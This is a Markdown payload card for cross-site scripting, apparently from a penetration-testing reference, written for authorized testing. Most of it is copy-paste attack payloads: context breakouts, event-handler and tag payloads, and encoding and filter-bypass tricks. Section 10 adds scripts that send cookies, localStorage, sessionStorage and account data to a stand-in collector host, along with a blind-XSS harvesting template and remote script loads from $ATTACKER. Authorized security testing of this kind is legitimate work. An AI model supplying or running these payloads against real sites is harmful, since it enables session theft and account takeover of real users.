# Cross-Site Scripting (XSS) — Payload Card

> Copy-paste companion to [vulns/03-xss.md](../vulns/03-xss.md). Authorized targets only. Minimal proof first.

**Rule:** identify the exact sink context before choosing a payload. `alert(1)` is a lab proof; real impact is proven with the smallest same-origin action on an account you own. Theory: [vulns/03-xss.md](../vulns/03-xss.md) · chains: [chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md).

---

## 1. Context probes (canary first)

Inject a unique canary (e.g. `xss7f3a`) and inspect the **raw HTTP response**, not only the rendered page.

| Context | Probe | Confirms |
|---|---|---|
| HTML text | `<b>X</b>` / `xss7f3a<b>X</b>` | Raw `<` survives; tag is parsed, not entity-encoded |
| Double-quoted attribute | `" onmouseover="alert(1)` or `" data-x="CANARY` | `"` breaks out; new attribute appears |
| Single-quoted attribute | `' autofocus onfocus='alert(1)` or `' data-x='CANARY` | `'` breaks out |
| Unquoted attribute | ` autofocus onfocus=alert(1) ` or `x onmouseover=alert(1) ` | Space ends the value; attribute injected |
| URL attribute (`href`, `src`, `action`, `formaction`) | `javascript:alert(1)` | Scheme survives sanitization |
| JS single-quoted string | `';alert(1)//` | Quote closes the string; `//` comments the suffix |
| JS double-quoted string | `";alert(1)//` | Same for `"` |
| Template literal | `${alert(1)}` | Expression evaluated inside backticks |
| HTML comment | `--><b>X</b>` (also `--!>`) | Breaks out of `<!-- ... -->` |
| Inside `<script>` | `</script><b>X</b>` | HTML parser closes the script block first |
| RCDATA (`<textarea>`, `<title>`) | `</textarea><b>X</b>`, `</title><b>X</b>` | Closing tag returns to normal HTML parsing |
| Rawtext (`<style>`, `<xmp>`) | `</style><b>X</b>` | Same idea for rawtext elements |

```bash
# Baseline vs probe; URL-encode probe characters
curl -sk "$TARGET/search?q=xss7f3a%3Cb%3EX%3C%2Fb%3E"
curl -sk "$TARGET/profile?name=xss7f3a%22%20onmouseover%3D%22alert(1)"
# In Burp: Repeater, search the response for the raw canary; confirm execution in a real browser
```

---

## 2. Minimal proofs

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
```

- Use a unique dialog value (`alert('XSS-7f3a')`) so evidence is unambiguous.
- If `alert` is filtered or hooked, substitute `print(1)`, `confirm(1)`, `prompt(1)`, or `alert(document.domain)` (proves origin).
- `<script>` injected via `innerHTML` does **not** execute (HTML spec); it works when parsed by the HTML parser (server-side reflection, `document.write`, fresh page load).

---

## 3. Event-handler payloads

Automatic (no user interaction) vs interaction-driven matters for proof and for stored/blind XSS.

```html
<!-- Automatic -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
<body onload=alert(1)>
<video><source src=x onerror=alert(1)></video>
<video src=x onerror=alert(1)></video>
<audio src=x onerror=alert(1)></audio>
<marquee onstart=alert(1)>x</marquee>
<marquee loop=1 width=0 onfinish=alert(1)>x</marquee>
<input autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<select autofocus onfocus=alert(1)>
<iframe srcdoc="<script>alert(1)</script>"></iframe>
<!-- Interaction-driven -->
<div onmouseover=alert(1)>hover</div>
<div onclick=alert(1)>click</div>
<div onpointerover=alert(1)>pointer</div>
<div onanimationstart=alert(1) style="animation-name:x">anim</div>
<div onscroll=alert(1) style="overflow:auto;height:20px">x<br>y<br>z</div>
<img src=x onerror="throw onerror=alert,1">   <!-- no parentheses needed -->
```

Handlers are case-insensitive in HTML (`OnErRoR=`). If `on\w+=` is stripped, switch to `<script>` or URL-based execution (section 7).

---

## 4. Tag payloads

```html
<script>alert(1)</script>
<script src="https://$ATTACKER/x.js"></script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<svg><script>alert(1)</script></svg>
<details open ontoggle=alert(1)>
<video><source src=x onerror=alert(1)></video>
<body onload=alert(1)>
<marquee onstart=alert(1)>x</marquee>
<input autofocus onfocus=alert(1)>
<iframe srcdoc="<img src=x onerror=alert(1)>"></iframe>
<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></object>
<embed src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
```

- `PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==` decodes to `<script>alert(1)</script>`.
- Tag choice is filter-dependent: `<svg>`, `<details>`, `<video>`, `<marquee>`, `<input>`, `<body>` are the usual fallbacks when `<script>`/`<img>` are denylisted.
- Mutation XSS (mXSS) arises when a sanitizer serializes one parse tree and the browser re-parses it into executable markup; retest every sanitizer with its own output, not only raw input.

---

## 5. Attribute-context payloads

| Sink shape | Breakout payload |
|---|---|
| `<input value="INPUT">` | `" autofocus onfocus="alert(1)` |
| `<input value='INPUT'>` | `' autofocus onfocus='alert(1)` |
| `<input value=INPUT>` | ` autofocus onfocus=alert(1) ` |
| `<div data-x="INPUT">` | `" onmouseover="alert(1)` |
| `<a href="INPUT">` | `javascript:alert(1)` |
| `<a href="INPUT">` (scheme filter) | `java&#x09;script:alert(1)` (tab stripped by URL parser) |
| `<form action="INPUT">` / submit button | `javascript:alert(1)` via `action`/`formaction` |
| `<iframe src="INPUT">` | `javascript:alert(1)` or `data:text/html;base64,...` (browser/CSP dependent) |
| `<img src="INPUT">` | `x" onerror="alert(1)` |
| `<svg><a xlink:href="INPUT">` | `javascript:alert(1)` |

Notes:

- The trailing quote in `" autofocus onfocus="alert(1)` is supplied by the original HTML around the injection point.
- `autofocus` + `onfocus` fires without interaction in current browsers; `onmouseover`/`onclick` need user action.
- In JS-set attributes (`setAttribute`, `innerHTML`), HTML entities are not decoded the same way; test raw first, then encoded.

---

## 6. JS-context breakouts

| Enclosing construct | Breakout |
|---|---|
| `var a = 'INPUT';` | `';alert(1)//` |
| `var a = "INPUT";` | `";alert(1)//` |
| `` var a = `INPUT`; `` | `${alert(1)}` or `` `;alert(1)// `` |
| `foo('INPUT')` | `');alert(1)//` |
| `{"a":"INPUT"}` | `";alert(1)//` |
| Inside `<script>` block (HTML parser active) | `</script><script>alert(1)</script>` |
| Inside `<!-- <script> ...` wrapper | `--><script>alert(1)</script>` |
| JS line comment `// INPUT` | `\nalert(1)//` |

```js
';alert(1)//
";alert(1)//
`;alert(1)//
${alert(1)}
</script><script>alert(1)</script>
';eval(name)//
```

- Inside `<script>`, HTML entities are **not** decoded; send raw quotes. Inside a quoted attribute that lands in JS, both layers may apply.
- U+2028/U+2029 are valid in JS string literals since ES2019 and no longer break strings in modern engines.

---

## 7. `javascript:` and `data:` URL payloads

```text
javascript:alert(1)
javascript:alert(document.domain)
javascript:fetch('/api/me').then(r=>r.text()).then(t=>location='https://$COLLAB/?'+encodeURIComponent(t))
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
```

- Valid sinks: `<a href>`, `<area href>`, `<form action>`, `<button formaction>`, `<iframe src>`, `<object data>`, `<embed src>`.
- `javascript:` runs in the page's origin when activated (click or programmatic navigation). Modern Chrome blocks top-level `data:` navigation; `object`/`embed`/`iframe` data URLs are browser- and CSP-dependent.
- If parentheses or quotes are filtered, URL-encode them inside the `javascript:` URL or move logic into `eval(name)` with the payload set via `window.name`.

---

## 8. Encoding tricks

| Technique | Example | Where it helps |
|---|---|---|
| HTML decimal / hex entities | `&#106;avascript:alert(1)`, `&#x6a;avascript:alert(1)` | Attribute values where entities are decoded before use |
| Entity-encoded control chars in URL | `java&#x09;script:alert(1)`, `java&#x0a;script:alert(1)` | URL-scheme filters; browser strips tab/newline in scheme |
| URL encoding | `%3Cscript%3Ealert(1)%3C%2Fscript%3E` | Query/POST values |
| Double URL encoding | `%253Cscript%253Ealert(1)%253C%252Fscript%253E` | App decodes twice (WAF decodes once) |
| JS Unicode escapes | `\u0061lert(1)` | Inside JS string executed via `eval`/script context |
| JS hex escapes | `\x61lert(1)` | Same, where `\u` is filtered |
| JS octal escapes | `\141lert(1)` | Sloppy-mode scripts only; not strict mode or templates |
| Char-code construction | `String.fromCharCode(97,108,101,114,116,40,49,41)` | Keyword filters on `alert` |
| Base64 + eval | `eval(atob('YWxlcnQoMSk='))` | Keyword filters; `YWxlcnQoMSk=` = `alert(1)` |
| Tagged template call | `alert\`1\`` | Filters that block `(` `)` |
| Mixed case | `<ScRiPt>`, `<ImG sRc=x OnErRoR=alert(1)>` | Case-sensitive keyword denylists |
| Slash as whitespace | `<svg/onload=alert(1)>` | Space filters between tag name and attribute |
| Tab / newline separators | `%09`, `%0a`, `%0d` between attributes | Space filters |

Entity-encoded tags (`&#60;script&#62;`) do **not** create markup in HTML text context — entities are decoded to text, not re-parsed as tags. Use entities for attribute/scheme bypasses, not for raw tag creation.

---

## 9. Filter-bypass tricks

| Filter blocks | Workaround | Example |
|---|---|---|
| `<script>`, `<img>` tags | Other tags with handlers; SVG/MathML; new elements | `<svg onload=alert(1)>`, `<details open ontoggle=alert(1)>`, `<video><source onerror=alert(1)>` |
| `on...=` handlers | `<script>`, `javascript:` URL, `srcdoc`, `data:` object | `<script>alert(1)</script>`, `<a href="javascript:alert(1)">x</a>` |
| `alert` | Alternate dialogs, computed property, Function/eval | `confirm(1)`, `prompt(1)`, `print(1)`, `top['al'+'ert'] (1)`, `window['al\u0065rt'] (1)`, `(alert)(1)`, `setTimeout('alert(1)')`, `[].constructor.constructor('alert(1)')()` |
| `(` and `)` | Tagged template; `throw` + comma; `onerror=eval` with encoded source | `alert\`1\``, `<img src=x onerror="throw onerror=alert,1">` |
| Quotes (`'` `"`) | Quote-free payload; backticks in JS; `String.fromCharCode` | `<img src=x onerror=alert(1)>` needs no quotes at all |
| Spaces | Slash inside tags, `%09`/`%0a`, JS comments `/**/` | `<svg/onload=alert(1)>`, `<img%09src=x%09onerror=alert(1)>` |
| `script` keyword | Nested single-pass strip; `srcdoc`; external loader in another tag | `<scr<script>ipt>alert(1)</script>` (survives naive single-pass removal) |
| Length limit | Shortest syntax; external script; `window.name` + `eval(name)` | `<svg onload=eval(name)>` (set `window.name` from another sink), `<script src=//$ATTACKER/x.js>` |
| Parenthesis-free + short | `eval(name)`, `import('//$ATTACKER/x.js')` | `import()` needs JS context, not an HTML handler |
| WAF signatures | Encoding layers, body format swap (JSON vs form), parameter pollution | See [bypass/00-waf-filter-bypass.md](../bypass/00-waf-filter-bypass.md) · [bypass/01-encoding-and-parsers.md](../bypass/01-encoding-and-parsers.md) |

---

## 10. Cookie/token theft and same-origin proof

**Lab or explicitly authorized tests only, on accounts you own, using a collector you control (`$COLLAB`).** Never collect real users' sessions.

```html
<!-- Cookie exfil via image beacon (collector you control) -->
<script>
new Image().src='https://$COLLAB/c?d='+encodeURIComponent(document.cookie);
</script>

<!-- POST exfil without CORS -->
<script>
fetch('https://$COLLAB/c',{method:'POST',mode:'no-cors',body:document.cookie});
</script>
```

`HttpOnly` cookies are not readable from JS. Real impact usually comes from tokens in `localStorage`/`sessionStorage`, CSRF tokens in the DOM, or same-origin API reads:

```js
// Same-origin read of the victim's own data, exfiltrated to $COLLAB (no CORS needed)
fetch('/api/me',{credentials:'include'}).then(r=>r.text())
  .then(t=>fetch('https://$COLLAB/me',{method:'POST',mode:'no-cors',body:t}));

// Minimal state change on your own account as impact proof
fetch('/api/profile',{method:'POST',credentials:'include',
  headers:{'Content-Type':'application/json'},
  body:JSON.stringify({displayName:'XSS-CANARY'})});
```

- Include `X-CSRF-Token` from a `<meta>` tag if the endpoint requires it: `document.querySelector('meta[name=csrf]').content`.
- For session theft proof, use your own second account/session, then confirm the action or token in your collector logs; redact tokens in the report.

### Blind XSS template

For stored fields rendered later in admin panels, support consoles, or logs. Unique ID ties the callback to the field.

```html
<script>
(function(){
  var id='BXSS-'+Math.random().toString(36).slice(2,10);
  var body=JSON.stringify({
    id:id, url:location.href, origin:location.origin, referrer:document.referrer,
    cookie:document.cookie, ls:JSON.stringify(localStorage), ss:JSON.stringify(sessionStorage),
    ua:navigator.userAgent, dom:document.documentElement.outerHTML.slice(0,3000)
  });
  if(navigator.sendBeacon){navigator.sendBeacon('https://$COLLAB/bxss',body);}
  else{new Image().src='https://$COLLAB/bxss?d='+encodeURIComponent(body.slice(0,1800));}
})();
</script>
```

- If the field length is tight, store `<script src="https://$COLLAB/b.js"></script>` and serve the template from `$COLLAB`.
- Host `$COLLAB` with `interactsh-client` or Burp Collaborator; look for DNS+HTTP interactions and the POST body.

---

## 11. CSP and exfiltration notes

- Check response headers: `Content-Security-Policy`, `Content-Security-Policy-Report-Only`, `X-Content-Type-Options`, `Trusted-Types`/`require-trusted-types-for`.
- `script-src` without `'unsafe-inline'`/nonce/hash blocks inline `<script>` and handlers; with a nonce or hash present, `'unsafe-inline'` is ignored by CSP2+ browsers.
- Even with script execution, exfil depends on `connect-src` (`fetch`/`sendBeacon`), `img-src` (`new Image`), `form-action` (form posts), or top-level navigation. Report CSP gaps as separate findings.
- Bypass patterns (JSONP endpoints, allowlisted CDNs, nonce reuse, base-uri hijacking, AngularJS gadgets): [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md).

---

## 12. DOM XSS sources and sinks

| Sources (attacker-influenced) | Sinks (dangerous) |
|---|---|
| `location.href`, `location.search`, `location.hash`, `location.pathname` | `innerHTML`, `outerHTML`, `insertAdjacentHTML` |
| `document.URL`, `document.documentURI`, `document.referrer` | `document.write`, `document.writeln` |
| `document.cookie`, `window.name`, `history.state` | `eval`, `Function`, string args to `setTimeout`/`setInterval` |
| `localStorage`, `sessionStorage`, `IndexedDB` | `location`/`location.href`/`assign`/`replace` with `javascript:` or attacker URLs |
| `postMessage` `event.data` (check `event.origin` too) | `element.src`/`href`/`setAttribute` on URL or event attributes, `iframe.srcdoc` |
| `fetch`/XHR/JSONP responses, `script.src` | `Range.createContextualFragment`, `DOMParser` output inserted via HTML, `script.src` (JSONP) |
| URL fragments parsed by client-side routers | Framework sinks: `dangerouslySetInnerHTML`, `v-html`, `bypassSecurityTrustHtml`, `[innerHTML]` |

---

## 13. Tools quick commands

```bash
# dalfox — reflection/XSS scanning with DOM and blind checks (authorized targets; keep rate low)
dalfox url "$TARGET/search?q=test" --deep-domxss
dalfox url "$TARGET/search?q=test" -b https://$COLLAB/x

# XSStrike — context-aware payloads
python3 xsstrike.py -u "$TARGET/search?q=test" --crawl

# kxss — find reflected parameters in a URL list (stdin)
cat urls.txt | kxss

# interactsh — blind XSS / OOB callbacks
interactsh-client -v
```

- **Burp Suite:** Repeater for context probes, Intruder with a short payload list, DOM Invader (Burp's browser) for DOM sources/sinks and `postMessage` tracing, Collaborator for blind callbacks.
- **Real browser confirmation:** Playwright/Chrome devtools or Burp browser; check the JS console and dialog handling; never call XSS confirmed from a grep alone.
- **Payload sources:** PortSwigger XSS cheat sheet, OWASP XSS Filter Evasion Cheat Sheet; adapt to the observed filter, don't spray.

---

## 14. Safety notes

- `alert(1)` is a lab proof. For real impact, prove the minimum on an account you own (one profile change, one read of your own `/api/me`, one callback to `$COLLAB`); do not steal real sessions or dump other users' data.
- Stored/blind payloads affect other users (admins). Only inject them where the program explicitly allows stored XSS testing, keep them benign, record where they were stored, and request cleanup/removal.
- Never use a third-party collector; use `$COLLAB`/`$ATTACKER` you control. Redact cookies/tokens in notes and reports.
- Do not cause denial of service (no infinite loops, heavy regexes, or huge DOM ops). Stop if you observe instability or real-user impact.
- Evidence: exact raw request/response, browser confirmation, callback timestamp, and the context analysis (source → transform → sink → impact).
